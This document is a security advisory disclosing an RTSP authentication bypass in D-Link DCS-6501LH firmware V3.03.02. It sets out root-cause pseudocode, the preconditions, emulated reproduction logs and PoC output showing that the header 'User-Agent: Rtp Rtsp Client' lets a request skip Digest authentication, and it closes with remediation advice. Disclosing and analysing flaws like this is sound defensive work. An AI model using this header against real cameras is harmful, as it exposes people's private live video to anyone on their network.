# [CVE-TBD] D-Link DCS-6501LH V3.03.02 RTSP Authentication Bypass via User-Agent Header

## VulDB Submission Fields

- Vendor: D-Link
- Product: DCS-6501LH
- Version or Commit: V3.03.02
- Vulnerability: Authentication Bypass (CWE-287)
- Advisory / Exploit URL: replace this with the URL of this directory after copying it to your public repository
- Description:

```
An authentication bypass vulnerability was discovered in D-Link DCS-6501LH firmware v3.03.02. The RTSP server of the main application aoni_ipc skips its Digest authentication for every request whose User-Agent header equals the string Rtp Rtsp Client: the request dispatchers HandleDlinkRTSP and RTSPSessionThread set a per-connection flag when they see that header, and the DESCRIBE, SETUP, PLAY, PAUSE, TEARDOWN and RTSP-over-HTTP handlers call ValidateAuthorizationHeader only when the flag is clear. The flaw can be used from the LAN only while the camera lets non-local clients into its RTSP sessions. By default the server rewrites every request for live/profile.0, live/profile.1 and live/echoshow that does not come from 127.0.0.1 to a non-existent session and answers 454, whatever headers or credentials are sent; that filter is a snapshot that aoni_ipc takes when it starts from the persistent setting Mydlink/oob_switch in /mnt/conf/SystemConfig.ini (stored by the camera for MDB attribute ctrl.0.64), and the setting takes effect only at the next start of aoni_ipc, so the header alone achieves nothing until the switch has been stored and the camera has been restarted. In that state any device on the local network sends PLAY to rtsp://<camera>:554/live/profile.0 with this User-Agent and receives 200 OK without the device password, while the same request with an ordinary User-Agent is answered with 401 Unauthorized. Reproduction: on a camera that was restarted with LAN access to its RTSP server switched on, run `python3 poc.py <camera-ip>`; it prints 200 OK for PLAY, PAUSE and TEARDOWN sent with the Rtp Rtsp Client header and no credentials, and 401 Unauthorized for the same requests with an ordinary header. Preconditions: network access to the camera's LAN and the camera having been restarted after Mydlink/oob_switch was set to 1. Proposed CVSS:3.1/AV:A/AC:H/PR:N/UI:N/S:U/C:H/I:N/A:N (5.3).
```

---

## Technical Disclosure

### Summary

The RTSP server inside `aoni_ipc` trusts a request header. When a request carries
`User-Agent: Rtp Rtsp Client`, the dispatcher marks the connection and none of the method
handlers asks for Digest credentials any more. The header is a plain string that any client can
send.

The server is normally not reachable from the LAN: requests for the stream sessions that do
not originate from `127.0.0.1` are redirected to a non-existent session. That protection is a
device state, fixed when `aoni_ipc` starts. Only in the state "LAN clients allowed" does the
header turn into an authentication bypass - and then it opens the stream to everyone on the
LAN without the device password.

### Affected Product and Firmware

- Vendor: D-Link
- Product: DCS-6501LH (hardware revision C1)
- Firmware: **V3.03.02**, the newest version published by D-Link for this model
- Upgrade package `DCS6501LH_REVC_FIRMWARE_303B02.zip`, sha256
  `d30c1451f6593b6c02f8b794303311b988c948975ea075ab00ca26f79c21bf58`
- `/mnt/mtd/aoni_ipc` inside its app partition (`mtd.bin`, sha256
  `73ee66c4bc5323fc9c2242ea7500b718436fc828dbd03848683bc27573844312`), sha256
  `8f010ddcdf27853e3048971e770611d5261b8caa5f53ce8e6b96393b54a2c559`
  (`AONI_IPC Make On Aug  4 2025 18:08:26 V3.03.02`, Ingenic T31, MIPS32r2 little-endian)
- Other firmware versions and other cameras built on the same application were not tested.

### Vulnerability Details and Root Cause

**The flag.** Both dispatchers execute this before any handler runs:

```c
/* HandleDlinkRTSP 0x004F8770 (URLs with profile.0 / profile.1)  */
/* RTSPSessionThread 0x004F9274 (all other URLs)                 */
RequestMsgHeader = GetRequestMsgHeader(msg, "User-Agent");
if ( RequestMsgHeader && !strcmp(RequestMsgHeader, "Rtp Rtsp Client") )
    conn[42] = 1;                       /* offset 168 of the connection structure */
```

**The gate in every handler.**

```c
/* RTSPPlayHandle 0x004F6AF4; identical in DESCRIBE 0x004F7E1C, PAUSE 0x004F6878,
   TEARDOWN 0x004F6624, HTTPGetHandle 0x00504580 (RTSP over HTTP) */
if ( !conn[42] ) {
    if ( session->need_auth && ValidateAuthorizationHeader(conn) )
        return error;                   /* 401 when no Authorization header is present */
}
/* RTSPSetupHandle 0x004F7248 */
if ( !conn[42] && session->need_auth ) { ValidateAuthorizationHeader(conn) ... }
```

`session->need_auth` is set by `FindRTSPSession` (0x004F3D7C) from
`pf_cfg_is_rtsp_need_auth()` (0x0047C9F4), which always returns 1. The server therefore always
intends to authenticate; `conn[42]` is the only way around it. The flag is set from a string
in the request and is not tied to the loopback address or to any secret.

**The filter in front of it.** `HandleDlinkRTSP`:

```c
if ( strstr(uri, "live/profile.0") || strstr(uri, "live/profile.1") ) {
    if ( g_ip_fliter == 1 && strcmp(client_ip, "127.0.0.1") )
        strcpy(uri, "alexa/V4Jq3vNBDpMl");        /* no such session -> 454 */
}
RTSPSession = FindRTSPSession(server, uri);
```

`RTSPSessionThread` does the same for `live/echoshow`. `g_ip_fliter` is set once in
`Rtsp_server_start` (0x004727DC): `RtspServer_set_ip_filter(dword_788AE4 == 0)`, where
`dword_788AE4` was read from `[Mydlink] oob_switch` by `mydlink_default_sys_info`
(0x0049154C) when the process started. The stored switch is written by
`mdb_ctrl_OOBSevicesSwitch_handle` (0x0049F5A8, MDB attribute `ctrl.0.64`):

```c
if ( T == 1 && O != dword_788AE4 ) {
    dword_788AE4 = O;
    Config_Write_Params("Mydlink", "oob_switch", 0, O);   /* stored value only */
    mydlink_event_msg_send(24, dword_788AE4);
}
```

Nothing here calls `RtspServer_set_ip_filter`; the running server keeps the value it was
started with.

### Vulnerable Component / Function / Call Chain

```
[stored state] Mydlink/oob_switch = 1  --(written by mdb_ctrl_OOBSevicesSwitch_handle 0x0049F5A8)
[aoni_ipc starts] mydlink_default_sys_info 0x0049154C: INI -> dword_788AE4
                   Rtsp_server_start 0x004727DC: g_ip_fliter = 0
[LAN client]  PLAY rtsp://<camera>:554/live/profile.0  +  User-Agent: Rtp Rtsp Client
      RTSPSessionThread 0x004F9274 -> HandleDlinkRTSP 0x004F8770
          conn[42] = 1                      <- root cause
          filter off -> FindRTSPSession ok
      RTSPPlayHandle 0x004F6AF4
          conn[42] != 0 -> ValidateAuthorizationHeader 0x004F5FC8 NOT called
          -> 200 OK
```

### State Dependency Analysis

| Item | Detail |
|---|---|
| State variable `s` | `g_ip_fliter` (0 = LAN clients may reach the sessions) |
| Storage | `/mnt/conf/SystemConfig.ini`, `[Mydlink] oob_switch` (config partition) |
| Writer `W` | `mdb_ctrl_OOBSevicesSwitch_handle` (MDB `ctrl.0.64`) writes the INI; the filter itself is not touched |
| Loading | `mydlink_default_sys_info` copies the INI value into RAM and `Rtsp_server_start` derives `g_ip_fliter` from it - once per process start |
| Reader `R` | `HandleDlinkRTSP`, `RTSPSessionThread`, on every request |
| Effect timing | next start of `aoni_ipc` (restart, power-cycle, firmware upgrade) |
| Gate | the session is found (otherwise `454 Session Not Found`) |
| Sink | method handler without `ValidateAuthorizationHeader` |

A second way into the same state is production mode (`pf_mydlink_init` calls
`RtspServer_set_ip_filter(0)` there); it is covered by the separate finding on the
production-test service.

### Why Parameter Constraints Are Insufficient

The INPUT constraint is one header line and is trivial to satisfy. It is not enough:

- with the filter on, the header changes nothing: `PLAY`, `PAUSE` and `TEARDOWN` with the
  header are answered `454`, exactly like requests without it (verified 3/3); even the correct
  device password does not get a LAN client past the filter;
- storing the switch while the camera runs does not help either: the INI then holds
  `oob_switch = 1`, the running server still filters, and the request is still `454`
  (verified 3/3);
- only after `aoni_ipc` has been started again does the same request return `200`.

No request parameter can produce that state: the request has no data flow into `oob_switch`,
`dword_788AE4` or `g_ip_fliter`.

### Required Operation Sequence

1. **State**: `Mydlink/oob_switch` is stored as `1` on the camera (MDB attribute `ctrl.0.64`
   with `T=1&O=1`).
2. **Effect**: `aoni_ipc` is started again - restart or power-cycle of the camera.
3. **Target request**: RTSP `PLAY` (then `PAUSE`, `TEARDOWN`) on `/live/profile.0` with
   `User-Agent: Rtp Rtsp Client` and no `Authorization` header.

The PoC script shows the three steps in this order.

### Counterfactual Validation

Emulated camera, three rounds (`R*` = request with the header and no credentials):

| Group | Sequence | Result (3/3) |
|---|---|---|
| A | filter on, running instance, R\* | `454 Session Not Found` |
| C | same instance: switch stored through the camera's own MDB path (`mdb set ctrl.0.64 "T=1&O=1"`), then R\* | INI `oob_switch = 1`, filter still on, `454` |
| B | restart, R\* | filter off, `PLAY 200`, `PAUSE 200`, `TEARDOWN 200` |
| B control | same instance, request with an ordinary `User-Agent`, no credentials | `401 Unauthorized` on `TEARDOWN` and on `PLAY` |
| B-P | production mode instead of the switch, R\* / control | `200` / `401` |
| D | switch stored and restarted, no request | no handler executed |

### Deduplication Record

| Source | Query | Result |
|---|---|---|
| NVD API 2.0 | `"Rtp Rtsp Client"`, `D-Link RTSP User-Agent`, `D-Link camera RTSP authentication bypass User-Agent`, `D-Link DCS-6501LH RTSP`, `D-Link DCS RTSP digest bypass` | 0 records each |
| NVD API 2.0 | `DCS-6501LH` | 2 records: CVE-2026-113735, CVE-2026-125079 (credentials) |
| NVD API 2.0 / cveawg | `DCS-8300LH` (sibling model) | 6 records CVE-2023-51624 ... 51629: two buffer overflows inside `ValidateAuthorizationHeader`, four ONVIF flaws - no header-based skip |
| D-Link advisory SAP10370 | full list | the same six issues; no User-Agent condition, no RTSP filter |
| VulDB (web search) | `site:vuldb.com D-LINK RTSP "authentication bypass" OR "User-Agent" ...` | no entry for this issue |
| GitHub code search | `"Rtp Rtsp Client"`, `"g_ip_fliter"`, `"RtspServer_set_ip_filter"` | one unrelated file / 0 / 0 |
| Public write-ups | `bmork/defogger`, Home Assistant community thread on DCS-6500LH/6100LH | local RTSP documented with `admin:<PIN>` only; no header trick mentioned |

### Authentication Requirements and Attack Conditions

- The attacker needs no credential: that is the defect.
- Preconditions: (1) the camera was last started with `oob_switch = 1`; (2) the attacker can
  reach TCP 554 on the camera's LAN.
- No user interaction is needed once the preconditions hold.

### Proof of Concept and Reproduction

`poc.py` in this directory sends only RTSP session commands and tears the session down; it does
not change any configuration.

```
python3 poc.py <camera-ip> [--port 554] [--yes]
```

Output of an end-to-end run on the emulated camera (the two pauses were used to store the
switch and to restart the application):

```
[step 0] control: target request before the state exists
   User-Agent: 'Rtp Rtsp Client'  (magic header, no credentials)
      PLAY     -> RTSP/1.0 454 Session Not Found
      PAUSE    -> RTSP/1.0 454 Session Not Found
      TEARDOWN -> RTSP/1.0 454 Session Not Found
[step 1] state: LAN access to the RTSP server switched on (Mydlink/oob_switch = 1)
    press Enter when done ... 
[step 2] effect: restart the camera and wait until it has started
    press Enter when done ... 
[step 3] target: magic User-Agent, no credentials
   User-Agent: 'Rtp Rtsp Client'  (magic header, no credentials)
      PLAY     -> RTSP/1.0 200 OK
      PAUSE    -> RTSP/1.0 200 OK
      TEARDOWN -> RTSP/1.0 200 OK
[step 4] control: normal User-Agent, no credentials
   User-Agent: 'lab-client'  (normal header, no credentials)
      TEARDOWN -> RTSP/1.0 401 Unauthorized
   User-Agent: 'lab-client'  (normal header, no credentials)
      PLAY     -> RTSP/1.0 401 Unauthorized

RESULT: before the state [454, 454, 454], after the state with the magic header [200, 200, 200], with a normal header [401, 401]
The RTSP session was accepted without credentials: authentication bypass confirmed.
```

### Observed Results and Evidence

The firmware was run in an emulated environment (chroot into the extracted firmware under
`qemu-mipsel-static`, private mount, PID and network namespaces on a lab host `<host>`, tree
under `<rehost-dir>`). The camera has no ISP or video encoder there, so the tested copy of
`aoni_ipc` differs from the shipped binary in two groups of functions only (`System_Hal_init`
returns 0; seven `av_stream_*` accessors return failure - 24 instruction words, sha256 of the
test copy `5bd76e4d28bd2a240a016cd688f035e29c3cb3795b8ae9b80b90bcb297ce7cf3`). The RTSP
dispatcher and handlers were not modified; the addresses above are those of the shipped binary.

Three rounds, one shown (`filter` = the firmware's log line `RTSP server ip filter : <n>`):

```
A r1 | filter='1' ini_oob=0 | R* : PLAY -> RTSP/1.0 454 Session Not Found | TEARDOWN -> RTSP/1.0 454 Session Not Found
C r1 | write state at runtime: mdb set -> 'T=1&O=1'  mdb get -> 'I=0&T=1&O=1'
C r1 | filter='1' ini_oob=1 | R* after the write, same instance: PLAY -> RTSP/1.0 454 Session Not Found | TEARDOWN -> RTSP/1.0 454 Session Not Found
B r1 | after restart filter='0' ini_oob=1 | R* : PLAY -> RTSP/1.0 200 OK | PAUSE -> RTSP/1.0 200 OK session=0 | TEARDOWN -> RTSP/1.0 200 OK
B r1 | control (normal User-Agent, no credentials), each on its own connection: TEARDOWN -> RTSP/1.0 401 Unauthorized ; PLAY -> RTSP/1.0 401 Unauthorized
B-P r1 | product mode filter='0' | R* : PLAY -> RTSP/1.0 200 OK | control : TEARDOWN -> RTSP/1.0 401 Unauthorized ; PLAY -> RTSP/1.0 401 Unauthorized
D | state present, restarted, NO request sent | filter='0' ini_oob=1 | handler_log_lines=0
```

Per method, filter off, no credentials. Left: `OPTIONS, DESCRIBE, SETUP, PLAY, PAUSE, TEARDOWN`
sent in this order on one connection with an ordinary `User-Agent`; right: the same sequence
with `User-Agent: Rtp Rtsp Client`:

```
                      ordinary User-Agent              Rtp Rtsp Client
OPTIONS               200 OK                            200 OK
DESCRIBE              400 Bad Request (see note)        400 Bad Request (see note)
SETUP                 401 Unauthorized                   459 Aggregate Option Not Allowed
PLAY                  401 Unauthorized                   200 OK   session=0
PAUSE                 455 Method Not Valid in this State 200 OK
TEARDOWN              455 Method Not Valid in this State 200 OK
```

`455` on the left follows from the refused `PLAY` (no session exists). Sent on its own
connection, `TEARDOWN` with an ordinary `User-Agent` is answered `401 Unauthorized`.

With the filter on, every request is `454`, with or without the header and also with the correct
device password.

Not observable in the emulation: RTP media reaching the client (no encoder). `DESCRIBE`
answers `400` there because the session has no stream; this is an artefact of the environment.

### Security Impact

On a camera that was started with LAN access to its RTSP server switched on, the device
password is the only protection of the live video stream. Any device on the same network can
send the one header line and receive the stream without knowing that password, and can control
its own session (`PLAY`, `PAUSE`, `TEARDOWN`). The same header also removes the authentication
step from `DESCRIBE`, `SETUP` and the RTSP-over-HTTP `GET` handler.

Limits: the default state of the camera filters LAN clients, so the bypass depends on the
stored switch. Which user action stores `oob_switch = 1` on a camera in the field was not
identified; the control id is not in the list the device advertises to the service layer, and
D-Link documents this model as not supporting RTSP URLs. In the test the switch was stored
through the camera's own MDB interface, the path its service layer uses.

### CWE and CVSS Vector

- CWE-287: Improper Authentication
- CVSS:3.1/AV:A/AC:H/PR:N/UI:N/S:U/C:H/I:N/A:N - 5.3 (Medium)

`AC:H` stands for the precondition (the switch stored before the last start); `C:H` for the
video stream that an accepted `PLAY` delivers; nothing was changed on the camera, hence
`I:N` and `A:N`.

### Related CVEs / Novelty Analysis

- CVE-2023-51624 and CVE-2023-51626 (D-Link DCS-8300LHv2): stack-based buffer overflows inside
  the same `ValidateAuthorizationHeader`. Here that function is simply not called; different
  root cause and different fix.
- CVE-2026-125079 (DCS-6501LH): hard-coded default PIN. Here no PIN is used at all.
- CVE-2026-113735 (DCS-6501LH): predictable root password. Unrelated to the RTSP server.
- D-Link release notes of the family ("Fixed the security issue about RTSP server") refer to
  earlier versions; the header condition is present in 3.03.02 of August 2025.

### Suggested Remediation

- Remove the `User-Agent` check from `HandleDlinkRTSP`, `RTSPSessionThread` and
  `HTTPServerThreadFunc`; decide trust from the peer address (loopback) or from a credential,
  never from a header value.
- Make the internal client authenticate, or keep the loopback exception for the internal relay
  only.
- Apply configuration changes to the filter immediately or document clearly that a restart is
  required.

### Disclosure Status

- Reported to the vendor: yes.
- CVE assigned: no (CVE-TBD).
- Public disclosure: this directory only; no public advisory yet.
